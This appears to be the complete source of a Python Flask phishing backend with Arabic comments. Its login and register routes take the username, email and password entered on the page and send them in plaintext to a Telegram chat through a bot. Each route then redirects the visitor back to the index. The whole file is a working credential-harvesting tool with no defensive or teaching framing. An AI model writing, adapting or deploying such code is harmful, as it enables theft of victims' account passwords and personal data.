from flask import Flask, render_template, request, redirect, url_for
import telebot
import os

app = Flask(__name__)

# قراءة التوكن والآيدي من البيئة (env)
BOT_TOKEN = os.getenv("BOT_TOKEN")
CHAT_ID = os.getenv("CHAT_ID")

bot = telebot.TeleBot(BOT_TOKEN)

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username')
    password = request.form.get('password')

    # إرسال البيانات للتليجرام
    message = f"🔑 تسجيل دخول جديد:\n👤 المستخدم: {username}\n🔒 كلمة السر: {password}"
    bot.send_message(CHAT_ID, message)

    return redirect(url_for('index'))

@app.route('/register', methods=['POST'])
def register():
    email = request.form.get('email')
    username = request.form.get('username')
    password = request.form.get('password')

    # إرسال البيانات للتليجرام
    message = f"🆕 حساب جديد:\n📧 الايميل: {email}\n👤 المستخدم: {username}\n🔒 كلمة السر: {password}"
    bot.send_message(CHAT_ID, message)

    return redirect(url_for('index'))

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)